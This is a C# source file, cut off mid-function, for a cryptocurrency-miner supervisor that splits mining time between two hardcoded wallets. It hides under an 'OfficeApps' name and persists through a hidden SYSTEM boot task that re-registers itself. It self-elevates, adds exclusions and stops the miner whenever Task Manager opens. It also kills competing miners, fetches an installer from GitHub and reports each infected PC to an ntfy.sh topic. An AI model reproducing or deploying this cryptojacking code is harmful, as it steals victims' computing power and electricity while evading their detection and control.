using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Globalization;
using System.IO;
using System.Management;
using System.Net;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Security.Principal;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using Microsoft.Win32;

/*
    MINER-SPLIT.exe  v34

    One supervisor for both fleets:
      DUAL   (default)  : 20 % of mining time -> Wallet A, 80 % -> Wallet B
                          default cycle 18000 s = 1 h A + 4 h B (switch ramp loss ~0.3 %)
      NORMAL (--percent 100) : 100 % -> Wallet A, single-wallet mode
                          the percent is saved to C:\OfficeApps\split.cfg so a
                          reboot (boot task runs without arguments) keeps the mode.

    The split is measured in MINING TIME, not wall clock: the counter only
    advances while SRBMiner is actually running, not paused (Task Manager open)
    and not hung. If the PC is off or asleep, the counter stands still.

    Files:
      C:\OfficeApps\split.cfg            percent=<1..100> (persisted mode)
      C:\OfficeApps\split.state          seconds into the cycle (atomic write)
      C:\OfficeApps\pcid.txt             per-install random secret (unique PC-ID)
      C:\OfficeApps\stop.flag            STOP.bat marker (valid for that boot only)
      C:\OfficeApps\logs\split-YYYYMMDD.log
      C:\OfficeApps\logs\worker-YYYYMMDD.log   (SRBMiner)
      C:\OfficeApps\logs\history.csv     durable event + heartbeat history

    Boot task (OfficeAppsWorker): SYSTEM, Highest, boot trigger + every-5-min
    repetition (self-heal; single-instance mutex makes it a no-op while running),
    ExecutionTimeLimit PT0S, RestartOnFailure 1 min x 3, battery-safe, hidden.
*/

static class MinerSplit
{
    // ---- configuration ----------------------------------------------------
    const string Version    = "v34";
    const string WalletA    = "prl1p9ua7ny7ggllrq6tmh9ssusktv43tp90ty6359c7qujh5u2mheeesrz5wzx"; // 100 % on normal PCs, 20 % on dual
    const string WalletB    = "prl1pvt0vr20pehwpdkla4ug0zuhk8tsylhuyj9srymn5s7ts5cpnmgnsvz2fwz"; // 80 % on dual PCs
    const string Pools      = "prl-eu.kryptex.network:7048,prl.kryptex.network:7048";
    const string InstallDir = @"C:\OfficeApps";
    const string LogsDir    = @"C:\OfficeApps\logs";
    const string Supervisor = @"C:\OfficeApps\Worker.ps1";
    const string SelfName   = "MINER-SPLIT.exe";
    const string TaskName   = "OfficeAppsWorker";
    const string Installer  = "https://github.com/deniz-ulku/office-apps-worker/releases/download/v27/OFFICE-APPS-SETUP.bat";
    const string StatePath  = @"C:\OfficeApps\split.state";
    const string ConfigPath = @"C:\OfficeApps\split.cfg";
    const string PcidPath   = @"C:\OfficeApps\pcid.txt";
    const string StopFlag   = @"C:\OfficeApps\stop.flag";
    const string HistoryPath= @"C:\OfficeApps\logs\history.csv";
    const string MutexName  = "Global\\OfficeAppsSplit";
    const string StopEventName = "Global\\OfficeAppsSplitStop";
    const string Topic      = "m1n3r-7c4e9f2a8b3d5160";
    const string NotifyUrl  = "https://ntfy.sh/" + Topic;

    const int DefaultCycleSeconds   = 18000;   // 5 h = 1 h A + 4 h B (20 / 80)
    const int DefaultPercentA       = 20;
    const int WatchdogStaleSeconds  = 180;     // SRBMiner writes stats every 30 s
    const int ZeroHashSeconds       = 300;     // hashrate stuck at 0 for 5 min -> restart
    const int LoopSleepMs           = 2000;
    const int HeartbeatDefaultSecs  = 3600;    // hourly heartbeat
    const int StateSaveEveryMs      = 5000;
    const int TaskCheckEveryMs      = 30000;   // task ownership check (cheap file read)
    const int SupervisorSweepMs     = 15000;   // old Worker.ps1 sweeper
    const int PruneDays             = 7;
    const string MinMinerVersionDir = "SRBMiner-Multi-3-9-4";
    const long   MinMinerVersionKey = 3009004; // 3.9.4

    // ---- dynamic configuration -------------------------------------------
    static int CycleSeconds = DefaultCycleSeconds;
    static int PercentA     = DefaultPercentA;
    static int ASeconds     = 3600;
    static int HeartbeatSeconds = HeartbeatDefaultSecs;
    static bool CanTask     = true;

    static string PcId      = "PC-UNKNOWN";
    static string WorkerName = "worker";
    static string BootMarkerCached = null;

    // ---- runtime state ----------------------------------------------------
    static readonly object LogLock = new object();
    static readonly object CsvLock = new object();
    static Process MinerProcess = null;
    static int MinerPid = 0;
    static DateTime MinerStartedAt = DateTime.MinValue;
    static string CurrentWallet = null;
    static string CurrentPower = "";
    static double WorkSeconds = 0;
    static long LastSavedCounter = -1;
    static DateTime LastSaveUtc = DateTime.MinValue;
    static DateTime LastHeartbeatUtc = DateTime.MinValue;
    static DateTime LastTaskCheckUtc = DateTime.MinValue;
    static DateTime LastSupervisorSweepUtc = DateTime.MinValue;
    static DateTime NextStartAttemptUtc = DateTime.MinValue;
    static DateTime LastNonZeroHashUtc = DateTime.MinValue;
    static int StartFailures = 0;
    static readonly List<DateTime> WatchdogRestarts = new List<DateTime>();
    static readonly List<DateTime> CrashRestarts = new List<DateTime>();
    static DateTime LastCrashAlertUtc = DateTime.MinValue;
    static DateTime LastWatchdogAlertUtc = DateTime.MinValue;
    static EventWaitHandle StopEvent = null;

    // notifier queue
    class NotifyItem { public string Title; public string Tags; public string Priority; public string Body; }
    static readonly object NotifyLock = new object();
    static readonly Queue<NotifyItem> NotifyItems = new Queue<NotifyItem>();
    static AutoResetEvent NotifySignal = null;
    static Thread NotifyThread = null;
    static volatile bool NotifyDone = false;

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern bool MoveFileEx(string existing, string newName, int flags);

    // ---- entry point ------------------------------------------------------
    static int Main(string[] args)
    {
        try { ServicePointManager.SecurityProtocol = (SecurityProtocolType)3072; } catch { }
        try
        {
            AppDomain.CurrentDomain.UnhandledException += delegate(object s, UnhandledExceptionEventArgs e)
            {
                try { Log("UNHANDLED " + Convert.ToString(e.ExceptionObject)); } catch { }
            };
            return Run(args);
        }
        catch (Exception ex)
        {
            try { Log("FATAL " + ex.ToString()); } catch { }
            return 1;
        }
    }

    static string LogPath
    {
        get { return Path.Combine(LogsDir, "split-" + DateTime.Now.ToString("yyyyMMdd") + ".log"); }
    }

    static void Log(string line)
    {
        string msg = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss") + "  " + line + Environment.NewLine;
        lock (LogLock)
        {
            try
            {
                Directory.CreateDirectory(LogsDir);
                File.AppendAllText(LogPath, msg, new UTF8Encoding(false));
            }
            catch
            {
                try { File.AppendAllText(Path.Combine(Path.GetTempPath(), "MINER-SPLIT.log"), msg, new UTF8Encoding(false)); }
                catch { }
            }
        }
    }

    // ---- args / config ----------------------------------------------------
    static bool ArgFlag(string[] args, string flag)
    {
        for (int i = 0; i < args.Length; i++)
            if (string.Equals(args[i], flag, StringComparison.OrdinalIgnoreCase)) return true;
        return false;
    }

    static bool ArgInt(string[] args, string flag, out int value)
    {
        value = 0;
        for (int i = 0; i < args.Length - 1; i++)
        {
            if (string.Equals(args[i], flag, StringComparison.OrdinalIgnoreCase) &&
                int.TryParse(args[i + 1], NumberStyles.Integer, CultureInfo.InvariantCulture, out value))
                return true;
        }
        return false;
    }

    static int LoadSavedPercent()
    {
        try
        {
            if (File.Exists(ConfigPath))
            {
                foreach (string raw in File.ReadAllLines(ConfigPath))
                {
                    string line = raw.Trim();
                    if (line.Length == 0 || line.StartsWith("#")) continue;
                    int eq = line.IndexOf('=');
                    if (eq <= 0) continue;
                    string k = line.Substring(0, eq).Trim().ToLowerInvariant();
                    string v = line.Substring(eq + 1).Trim();
                    if (k == "percent")
                    {
                        int p;
                        if (int.TryParse(v, NumberStyles.Integer, CultureInfo.InvariantCulture, out p) && p >= 1 && p <= 100) return p;
                    }
                }
            }
        }
        catch { }
        return DefaultPercentA;
    }

    static void SaveConfigPercent(int p)
    {
        WriteAtomic(ConfigPath, "percent=" + p.ToString(CultureInfo.InvariantCulture) + Environment.NewLine, Encoding.ASCII);
    }

    static string ModeText
    {
        get { return PercentA >= 100 ? "single-100A" : ("dual-" + PercentA + "/" + (100 - PercentA)); }
    }

    static int Run(string[] args)
    {
        bool stopMode = ArgFlag(args, "--stop");
        if (stopMode) return StopRunning();

        int argPercent = 0, argCycle = 0, argHeartbeat = 0;
        bool hasPercent = ArgInt(args, "--percent", out argPercent) && argPercent >= 1 && argPercent <= 100;
        bool hasCycle = ArgInt(args, "--cycle", out argCycle) && argCycle >= 10 && argCycle <= 2592000;
        bool hasHeartbeat = ArgInt(args, "--heartbeat", out argHeartbeat) && argHeartbeat >= 5 && argHeartbeat <= 86400;
        bool elevatedAttempt = ArgFlag(args, "elevatedattempt");

        // capability probe / self-elevation
        bool canTask;
        if (IsSystem()) canTask = true;
        else canTask = CanCreateTask();
        if (!canTask)
        {
            if (!elevatedAttempt)
            {
                Relaunch(args);
                return 0;
            }
            Log("WARN cannot create a scheduled task even when elevated - continuing without boot persistence");
        }

        // effective settings (percent persists; cycle/heartbeat are runtime overrides)
        int savedPercent = LoadSavedPercent();
        PercentA = hasPercent ? argPercent : savedPercent;
        CycleSeconds = hasCycle ? argCycle : DefaultCycleSeconds;
        HeartbeatSeconds = hasHeartbeat ? argHeartbeat : HeartbeatDefaultSecs;
        ASeconds = (int)(((long)CycleSeconds * PercentA) / 100);
        if (ASeconds < 1) ASeconds = 1;
        if (ASeconds > CycleSeconds) ASeconds = CycleSeconds;

        // single instance
        Mutex mutex = null;
        try
        {
            bool createdNew;
            mutex = new Mutex(false, MutexName, out createdNew);
            bool owned = false;
            try { owned = mutex.WaitOne(0, false); }
            catch (AbandonedMutexException) { owned = true; }
            if (!owned)
            {
                Log("another instance is running - exiting (args=[" + string.Join(" ", args) + "])");
                try { mutex.Dispose(); } catch { }
                return 0;
            }
        }
        catch (UnauthorizedAccessException)
        {
            Log("another instance is running (mutex access denied) - exiting");
            return 0;
        }
        catch (Exception ex)
        {
            Log("FATAL mutex error: " + ex.Message);
            return 1;
        }

        try
        {
            return RunSupervisor(args, hasPercent, hasCycle, hasHeartbeat);
        }
        finally
        {
            try { mutex.ReleaseMutex(); } catch { }
            try { mutex.Dispose(); } catch { }
        }
    }

    static bool IsSystem()
    {
        try
        {
            using (WindowsIdentity wi = WindowsIdentity.GetCurrent())
                return wi != null && wi.User != null && wi.User.Value == "S-1-5-18";
        }
        catch { return false; }
    }

    // ---- supervisor run ---------------------------------------------------
    static int RunSupervisor(string[] args, bool hasPercent, bool hasCycle, bool hasHeartbeat)
    {
        BootMarkerCached = GetBootMarker();

        // STOP.bat stops for the current boot only; next boot clears the flag
        string stopFlag = ReadStopFlag();
        if (stopFlag != null && stopFlag == BootMarkerCached)
        {
            Log("stop flag set for this boot (" + BootMarkerCached + ") - not starting (run START.bat)");
            return 0;
        }
        if (stopFlag != null)
        {
            try { File.Delete(StopFlag); } catch { }
        }

        EnsureIdentity();
        SaveConfigPercent(PercentA);

        Log("MINER-SPLIT " + Version + " start pid=" + Process.GetCurrentProcess().Id +
            " args=[" + string.Join(" ", args) + "] mode=" + ModeText +
            " percent=" + PercentA + " cycle=" + CycleSeconds + "s A=" + ASeconds + "s heartbeat=" + HeartbeatSeconds + "s" +
            " pcid=" + PcId + " worker=" + WorkerName + " host=" + Environment.MachineName + " boot=" + BootMarkerCached +
            (hasCycle ? " (cycle override, not saved)" : "") + (hasHeartbeat ? " (heartbeat override, not saved)" : "") +
            " canTask=" + CanTask);

        StartNotifier();
        AddExclusions();

        // miner install / upgrade (v27 installer brings SRBMiner 3.9.4, MD5-checked)
        bool installOk = EnsureInstall();
        if (!installOk) Log("WARN miner 3.9.4 not confirmed after EnsureInstall: " + (FindMinerExe() ?? "no exe"));
        KillSupervisors();
        Thread.Sleep(1200);
        KillAllMiners();
        WaitNoMiner(5000);

        // permanent home + helper scripts + boot task
        string self = Path.Combine(InstallDir, SelfName);
        CopySelf(self);
        string taskExe = File.Exists(self) ? self : Process.GetCurrentProcess().MainModule.FileName;
        WriteHelperFiles();
        bool taskOk = RegisterTask(taskExe);

        // state (normalize to the current cycle / percent)
        long raw = LoadStateRaw();
        long normalized = raw;
        if (CycleSeconds > 0) normalized = raw % CycleSeconds;
        if (normalized < 0) normalized = 0;
        WorkSeconds = normalized;
        if (normalized != raw) Log("state normalized " + raw + " -> " + normalized + " (cycle=" + CycleSeconds + "s)");
        LastSavedCounter = -1;
        SaveState();

        PruneOldLogs();

        CurrentPower = EnsurePower() ?? "";
        StopEvent = new EventWaitHandle(false, EventResetMode.AutoReset, StopEventName);
        LastHeartbeatUtc = DateTime.UtcNow;
        LastTaskCheckUtc = DateTime.UtcNow;
        LastSupervisorSweepUtc = DateTime.UtcNow;

        Log("supervise: cycle=" + CycleSeconds + "s  A=" + ASeconds + "s (" + PercentA + "%)  state=" + (long)WorkSeconds +
            "  power=" + (CurrentPower.Length > 0 ? CurrentPower : "(default)") + "  miner=" + (FindMinerExe() ?? "none") +
            "  task=" + taskOk + "  boot=" + BootMarkerCached);

        AppendHistoryRow("SUPERVISOR_START", "", Process.GetCurrentProcess().Id, "", "", "",
            "mode=" + ModeText + " cycle=" + CycleSeconds + " percent=" + PercentA + " state=" + (long)WorkSeconds +
            " boot=" + BootMarkerCached + " task=" + taskOk + " install=" + installOk + " canTask=" + CanTask);

        Notify("Miner", "pick", "default",
            "MINING STARTED ON YOUR PC!  " + PcId + "  (" + Environment.MachineName + ")  " + ModeText +
            "  cycle=" + CycleSeconds + "s  worker=" + WorkerName + (taskOk ? "" : "  WARNING=no-boot-task"));

        SuperviseLoop(taskExe);
        return 0;
    }

    // ---- main loop --------------------------------------------------------
    static void SuperviseLoop(string selfPath)
    {
        Stopwatch tick = Stopwatch.StartNew();
        long lastTicks = tick.ElapsedTicks;
        bool paused = false;
        string lastError = null;
        DateTime lastErrorAt = DateTime.MinValue;

        while (true)
        {
            long nowTicks = tick.ElapsedTicks;
            double dt = (double)(nowTicks - lastTicks) / Stopwatch.Frequency;
            lastTicks = nowTicks;
            if (dt < 0) dt = 0;
            if (dt > 15)
            {
                Log("resume after " + ((int)dt) + "s gap (sleep/hibernate?) - gap not counted");
                dt = 0;
            }

            DateTime now = DateTime.Now;
            DateTime nowUtc = DateTime.UtcNow;

            try
            {
                // --- Task Manager watcher -------------------------------------
                if (TaskManagerOpen())
                {
                    if (!paused)
                    {
                        paused = true;
                        if (MinerAlive())
                        {
                            int pid = MinerPid;
                            Log("Task Manager open - stopping the miner (pid " + pid + ")");
                            KillOwnMiner();
                            KillAllMiners();
                            AppendHistoryRow("TM_PAUSE", CurrentTag(), pid, "", "", "", "miner stopped, counter frozen");
                        }
                        else
                        {
                            Log("Task Manager open - paused");
                            AppendHistoryRow("TM_PAUSE", CurrentTag(), 0, "", "", "", "paused");
                        }
                        SaveState();
                        LastHeartbeatUtc = nowUtc;
                    }
                    lastTicks = tick.ElapsedTicks;
                    dt = 0;
                    if (StopEvent.WaitOne(1500)) { HandleStop(); return; }
                    continue;
                }
                if (paused)
                {
                    paused = false;
                    Log("Task Manager closed - resuming");
                    AppendHistoryRow("TM_RESUME", CurrentTag(), 0, "", "", "", "counter=" + CounterSeconds);
                    LastHeartbeatUtc = nowUtc;
                    lastTicks = tick.ElapsedTicks;
                    dt = 0;
                }

                // --- power.txt change -> restart miner with new cap -----------
                string power = EnsurePower() ?? "";
                if (power != CurrentPower)
                {
                    Log("power.txt changed '" + CurrentPower + "' -> '" + power + "' - restarting miner");
                    AppendHistoryRow("POWER_CHANGE", CurrentTag(), MinerPid, "", "", "",
                        "from=" + CurrentPower + " to=" + power);
                    CurrentPower = power;
                    KillOwnMiner();
                    KillAllMiners();
                    WaitNoMiner(4000);
                    NextStartAttemptUtc = DateTime.MinValue;
                }

                // --- stray miners (another supervisor / old task) -------------
                bool alive = MinerAlive();
                KillStrayMiners(alive ? MinerPid : 0);

                // --- miner liveness / death -----------------------------------
                string prevWallet = CurrentWallet;
                if (!alive && MinerPid != 0)
                {
                    int deadPid = MinerPid;
                    int exitCode = -1;
                    try { if (MinerProcess != null && MinerProcess.HasExited) exitCode = MinerProcess.ExitCode; } catch { }
                    double ran = MinerStartedAt == DateTime.MinValue ? 0 : (now - MinerStartedAt).TotalSeconds;
                    Log("miner exited unexpectedly (pid=" + deadPid + " code=" + exitCode + " ran=" + ((int)ran) + "s)");
                    AppendHistoryRow("MINER_EXIT", TagForWallet(prevWallet), deadPid, "", "", "",
                        "code=" + exitCode + " ran_s=" + ((int)ran));
                    MinerPid = 0;
                    MinerProcess = null;
                    NextStartAttemptUtc = DateTime.MinValue;
                    CrashRestarts.Add(now);
                    PruneList(CrashRestarts, now.AddMinutes(-10));
                    if (CrashRestarts.Count >= 3 && (nowUtc - LastCrashAlertUtc).TotalMinutes >= 10)
                    {
                        LastCrashAlertUtc = nowUtc;
                        Notify("Miner alert", "warning", "high",
                            "MINER CRASHING  " + PcId + "  (" + Environment.MachineName + ")  " + CrashRestarts.Count +
                            " exits in 10 min  " + ModeText);
                    }
                }

                // --- watchdog: stale log / zero hashrate ----------------------
                MinerStats st = new MinerStats();
                if (alive)
                {
                    st = ReadMinerStats();
                    DateTime lastAct = MinerStartedAt;
                    if (st.HasLog && st.LogTime > lastAct) lastAct = st.LogTime;
                    double stale = (now - lastAct).TotalSeconds;
                    if (stale > WatchdogStaleSeconds)
                    {
                        Log("watchdog: miner log stale for " + ((int)stale) + "s (pid=" + MinerPid + ") - restarting");
                        AppendHistoryRow("WATCHDOG_STALE", CurrentTag(), MinerPid, "", "", "",
                            "stale_s=" + ((int)stale) + " ran_s=" + ((int)(now - MinerStartedAt).TotalSeconds));
                        NoteWatchdog(now, nowUtc);
                        KillOwnMiner();
                        KillAllMiners();
                        alive = false;
                    }
                    else if (st.HasHash)
                    {
                        if (st.Th > 0.001)
                        {
                            LastNonZeroHashUtc = now;
                        }
                        else if ((now - MinerStartedAt).TotalSeconds > ZeroHashSeconds &&
                                 (now - LastNonZeroHashUtc).TotalSeconds > ZeroHashSeconds)
                        {
                            Log("watchdog: hashrate zero for " + ((int)(now - LastNonZeroHashUtc).TotalSeconds) + "s (pid=" + MinerPid + ") - restarting");
                            AppendHistoryRow("WATCHDOG_ZERO", CurrentTag(), MinerPid, "0.00",
                                st.Accepted.ToString(CultureInfo.InvariantCulture), st.Rejected.ToString(CultureInfo.InvariantCulture),
                                "zero_s=" + ((int)(now - LastNonZeroHashUtc).TotalSeconds));
                            NoteWatchdog(now, nowUtc);
                            KillOwnMiner();
                            KillAllMiners();
                            alive = false;
                        }
                    }
                }

                // --- advance the mining-time counter --------------------------
                if (alive)
                {
                    WorkSeconds += dt;
                    if (WorkSeconds >= CycleSeconds)
                    {
                        while (WorkSeconds >= CycleSeconds) WorkSeconds -= CycleSeconds;
                    }
                }

                // --- choose wallet / switch or (re)start ----------------------
                bool isA = (PercentA >= 100) || (WorkSeconds < ASeconds);
                string target = isA ? WalletA : WalletB;
                string tag = isA ? ("A(" + PercentA + "%)") : ("B(" + (100 - PercentA) + "%)");

                alive = MinerAlive();
                if (alive && CurrentWallet != target)
                {
                    Log("switching " + TagForWallet(CurrentWallet) + " -> " + tag + " at counter=" + CounterSeconds + " (pid=" + MinerPid + ")");
                    SaveState();
                    KillOwnMiner();
                    KillAllMiners();
                    WaitNoMiner(4000);
                    alive = false;
                    NextStartAttemptUtc = DateTime.MinValue;
                }

                if (!alive)
                {
                    if (MinerPid != 0) { MinerPid = 0; MinerProcess = null; }
                    if (nowUtc >= NextStartAttemptUtc)
                    {
                        string err;
                        int pid = TryStartMiner(target, out err);
                        LastStartAttemptUtcTimestamp = nowUtc;
                        if (pid > 0)
                        {
                            bool switched = prevWallet != null && prevWallet != target;
                            bool restarted = prevWallet != null && prevWallet == target;
                            CurrentWallet = target;
                            MinerPid = pid;
                            MinerStartedAt = now;
                            LastNonZeroHashUtc = now;
                            StartFailures = 0;
                            NextStartAttemptUtc = DateTime.MinValue;
                            string evt = switched ? "SWITCH" : (restarted ? "MINER_RESTART" : "MINER_START");
                            Log((switched ? "SWITCHED -> " : (restarted ? "MINER RESTARTED -> " : "MINING TO ")) + tag +
                                "  wallet=" + target.Substring(0, 14) + "...  worker=" + WorkerName +
                                "  counter=" + CounterSeconds + "  pid=" + pid +
                                "  power=" + (CurrentPower.Length > 0 ? CurrentPower : "default"));
                            AppendHistoryRow(evt, tag, pid, "", "", "",
                                "wallet=" + (target == WalletA ? "A" : "B") + " counter=" + CounterSeconds +
                                " percent=" + PercentA + " cycle=" + CycleSeconds + " power=" + CurrentPower);
                            SaveState();
                            LastHeartbeatUtc = nowUtc;
                        }
                        else
                        {
                            StartFailures++;
                            if (StartFailures == 1 || StartFailures % 10 == 0)
                            {
                                Log("miner start failed (attempt " + StartFailures + "): " + err + " - retrying");
                                AppendHistoryRow("MINER_START_FAIL", tag, 0, "", "", "", "attempt=" + StartFailures + " err=" + CleanField(err));
                            }
                            int delay = Math.Min(30, 2 + StartFailures * 2);
                            NextStartAttemptUtc = nowUtc.AddSeconds(delay);
                            if (StartFailures % 10 == 0)
                            {
                                Log("repair: attempting miner install/upgrade");
                                bool ok = EnsureInstall();
                                if (ok)
                                {
                                    KillSupervisors();
                                    Thread.Sleep(500);
                                    KillAllMiners();
                                    WaitNoMiner(4000);
                                    RegisterTask(selfPath);
                                    NextStartAttemptUtc = DateTime.MinValue;
                                }
                            }
                        }
                    }
                }

                // --- periodic state save --------------------------------------
                if ((nowUtc - LastSaveUtc).TotalMilliseconds >= StateSaveEveryMs) SaveState();

                // --- heartbeat (CSV + ntfy) -----------------------------------
                if (MinerAlive() && (nowUtc - LastHeartbeatUtc).TotalSeconds >= HeartbeatSeconds)
                {
                    MinerStats hs = ReadMinerStats();
                    string hashStr = hs.HasHash ? hs.Th.ToString("0.00", CultureInfo.InvariantCulture) : "";
                    string validStr = hs.HasHash ? hs.Accepted.ToString(CultureInfo.InvariantCulture) : "";
                    string invalidStr = hs.HasHash ? hs.Rejected.ToString(CultureInfo.InvariantCulture) : "";
                    string hashTxt = hs.HasHash ? (hashStr + " TH/s") : "hashrate n/a";
                    string shareTxt = hs.HasHash ? ("shares " + validStr + "/" + invalidStr) : "shares n/a";
                    AppendHistoryRow("HEARTBEAT", CurrentTag(), MinerPid, hashStr, validStr, invalidStr,
                        "wallet=" + (CurrentWallet == WalletA ? "A" : "B") + " counter=" + CounterSeconds + " mode=" + ModeText);
                    Notify("Miner", "pick", "default",
                        "STILL MINING  " + PcId + "  (" + Environment.MachineName + ")  " + hashTxt + "  " + CurrentTag() +
                        "  " + shareTxt + "  " + ModeText);
                    LastHeartbeatUtc = nowUtc;
                }

                // --- task ownership check + old supervisor sweep --------------
                if ((nowUtc - LastTaskCheckUtc).TotalMilliseconds >= TaskCheckEveryMs)
                {
                    LastTaskCheckUtc = nowUtc;
                    if (CanTask && !VerifyTask(selfPath))
                    {
                        Log("task check: boot task missing or not owned by MINER-SPLIT - re-registering");
                        bool ok = RegisterTask(selfPath);
                        AppendHistoryRow("TASK_REPAIR", CurrentTag(), 0, "", "", "", "ok=" + ok);
                    }
                }
                if ((nowUtc - LastSupervisorSweepUtc).TotalMilliseconds >= SupervisorSweepMs)
                {
                    LastSupervisorSweepUtc = nowUtc;
                    KillSupervisors();
                }

                if (StopEvent.WaitOne(LoopSleepMs)) { HandleStop(); return; }
            }
            catch (Exception ex)
            {
                string em = ex.GetType().Name + ": " + ex.Message;
                if (em != lastError || (now - lastErrorAt).TotalSeconds > 60)
                {
                    Log("LOOP ERROR " + em);
                    AppendHistoryRow("ERROR", CurrentTag(), MinerPid, "", "", "", CleanField(em));
                    lastError = em;
                    lastErrorAt = now;
                }
                lastTicks = tick.ElapsedTicks;
                if (StopEvent.WaitOne(2000)) { HandleStop(); return; }
            }
        }
    }

    static DateTime LastStartAttemptUtcTimestamp = DateTime.MinValue;

    static void NoteWatchdog(DateTime now, DateTime nowUtc)
    {
        WatchdogRestarts.Add(now);
        PruneList(WatchdogRestarts, now.AddMinutes(-30));
        if (WatchdogRestarts.Count >= 3 && (nowUtc - LastWatchdogAlertUtc).TotalMinutes >= 10)
        {
            LastWatchdogAlertUtc = nowUtc;
            Notify("Miner alert", "warning", "high",
                "WATCHDOG RESTARTS  " + PcId + "  (" + Environment.MachineName + ")  " +
                WatchdogRestarts.Count + " restarts in 30 min  " + ModeText);
        }
    }

    static void PruneList(List<DateTime> list, DateTime cutoff)
    {
        for (int i = list.Count - 1; i >= 0; i--) if (list[i] < cutoff) list.RemoveAt(i);
    }

    static void HandleStop()
    {
        Log("stop requested - stopping miner and exiting");
        int pid = MinerPid;
        KillOwnMiner();
        KillAllMiners();
        WaitNoMiner(4000);
        SaveState();
        AppendHistoryRow("STOP", CurrentTag(), pid, "", "", "", "counter=" + CounterSeconds + " mode=" + ModeText);
        FlushNotify(2500);
    }

    static int StopRunning()
    {
        BootMarkerCached = GetBootMarker();
        WriteStopFlag();
        try
        {
            using (EventWaitHandle ev = EventWaitHandle.OpenExisting(StopEventName))
                ev.Set();
        }
        catch { }
        int myPid = Process.GetCurrentProcess().Id;
        DateTime deadline = DateTime.UtcNow.AddSeconds(12);
        while (DateTime.UtcNow < deadline)
        {
            bool other = false;
            try
            {
                foreach (Process p in Process.GetProcessesByName("MINER-SPLIT"))
                {
                    if (p.Id != myPid) { other = true; break; }
                }
            }
            catch { }
            if (!other) break;
            Thread.Sleep(250);
        }
        try
        {
            foreach (Process p in Process.GetProcessesByName("MINER-SPLIT"))
            {
                if (p.Id == myPid) continue;
                try { p.Kill(); } catch { }
            }
        }
        catch { }
        KillAllMiners();
        WaitNoMiner(5000);
        Log("stop completed (pid " + myPid + ", stop flag set for boot " + BootMarkerCached + ")");
        return 0;
    }

    // ---- state ------------------------------------------------------------
    static long CounterSeconds
    {
        get
        {
            long c = (long)Math.Floor(WorkSeconds);
            if (c < 0) c = 0;
            return c;
        }
    }

    static long LoadStateRaw()
    {
        try
        {
            if (File.Exists(StatePath))
            {
                string s = File.ReadAllText(StatePath).Trim();
                long v;
                if (long.TryParse(s, NumberStyles.Integer, CultureInfo.InvariantCulture, out v) && v >= 0) return v;
                Log("WARN state file invalid ('" + CleanField(s) + "') - starting from 0");
            }
        }
        catch (Exception ex) { Log("WARN state read failed: " + ex.Message); }
        return 0;
    }

    static void SaveState()
    {
        long c = CounterSeconds;
        if (CycleSeconds > 0 && c >= CycleSeconds) c = c % CycleSeconds;
        if (c == LastSavedCounter) return;
        if (WriteAtomic(StatePath, c.ToString(CultureInfo.InvariantCulture), Encoding.ASCII))
        {
            LastSavedCounter = c;
            LastSaveUtc = DateTime.UtcNow;
        }
    }

    // ---- atomic file write ------------------------------------------------
    static bool WriteAtomic(string path, string content, Encoding enc)
    {
        string tmp = path + ".tmp-" + Process.GetCurrentProcess().Id;
        try
        {
            string dir = Path.GetDirectoryName(path);
            if (!string.IsNullOrEmpty(dir)) Directory.CreateDirectory(dir);
            File.WriteAllText(tmp, content, enc ?? new UTF8Encoding(false));
            // atomic replace (same volume)
            if (MoveFileEx(tmp, path, 0x1 | 0x8)) return true; // REPLACE_EXISTING | WRITE_THROUGH
            try
            {
                if (File.Exists(path)) File.Replace(tmp, path, null);
                else File.Move(tmp, path);
                return true;
            }
            catch
            {
                File.Copy(tmp, path, true);
                try { File.Delete(tmp); } catch { }
                return true;
            }
        }
        catch (Exception ex)
        {
            try { if (File.Exists(tmp)) File.Delete(tmp); } catch { }
            Log("write " + Path.GetFileName(path) + " failed: " + ex.Message);
            return false;
        }
    }

    static void WriteIfChanged(string path, string content, Encoding enc)
    {
        try
        {
            if (File.Exists(path))
            {
                string cur = File.ReadAllText(path);
                if (cur == content) return;
            }
            WriteAtomic(path, content, enc);
        }
        catch (Exception ex) { Log("write " + Path.GetFileName(path) + " failed: " + ex.Message); }
    }

    // ---- stop flag --------------------------------------------------------
    static string ReadStopFlag()
    {
        try
        {
            if (File.Exists(StopFlag)) return File.ReadAllText(StopFlag).Trim();
        }
        catch { }
        return null;
    }

    static void WriteStopFlag()
    {
        try { File.WriteAllText(StopFlag, BootMarkerCached ?? GetBootMarker(), Encoding.ASCII); }
        catch (Exception ex) { Log("stop flag write failed: " + ex.Message); }
    }

    static string GetBootMarker()
    {
        if (BootMarkerCached != null) return BootMarkerCached;
        try
        {
            using (ManagementObjectSearcher s = new ManagementObjectSearcher("SELECT LastBootUpTime FROM Win32_OperatingSystem"))
            using (ManagementObjectCollection col = s.Get())
            {
                foreach (ManagementObject o in col)
                {
                    string raw = Convert.ToString(o["LastBootUpTime"]);
                    if (!string.IsNullOrEmpty(raw))
                    {
                        DateTime dt = ManagementDateTimeConverter.ToDateTime(raw);
                        BootMarkerCached = dt.ToString("yyyy-MM-dd HH:mm", CultureInfo.InvariantCulture);
                        return BootMarkerCached;
                    }
                }
            }
        }
        catch { }
        try
        {
            int tc = Environment.TickCount & 0x7fffffff;
            BootMarkerCached = DateTime.Now.AddMilliseconds(-tc).ToString("yyyy-MM-dd HH:mm", CultureInfo.InvariantCulture);
        }
        catch { BootMarkerCached = "unknown"; }
        return BootMarkerCached;
    }

    // ---- identity ---------------------------------------------------------
    static string ReadMachineGuid()
    {
        try
        {
            using (RegistryKey k = RegistryKey.OpenBaseKey(RegistryHive.LocalMachine, RegistryView.Registry64)
                                               .OpenSubKey(@"SOFTWARE\Microsoft\Cryptography"))
            {
                if (k != null) return Convert.ToString(k.GetValue("MachineGuid", ""));
            }
        }
        catch { }
        return "";
    }

    static string ToHex(byte[] b)
    {
        StringBuilder sb = new StringBuilder(b.Length * 2);
        for (int i = 0; i < b.Length; i++) sb.Append(b[i].ToString("x2"));
        return sb.ToString();
    }

    static string Sha256Hex(string s)
    {
        using (SHA256 sha = SHA256.Create())
        {
            byte[] h = sha.ComputeHash(Encoding.UTF8.GetBytes(s));
            return ToHex(h);
        }
    }

    static string SanitizeAlnum(string s, int maxLen)
    {
        if (s == null) return "";
        StringBuilder sb = new StringBuilder();
        foreach (char c in s)
        {
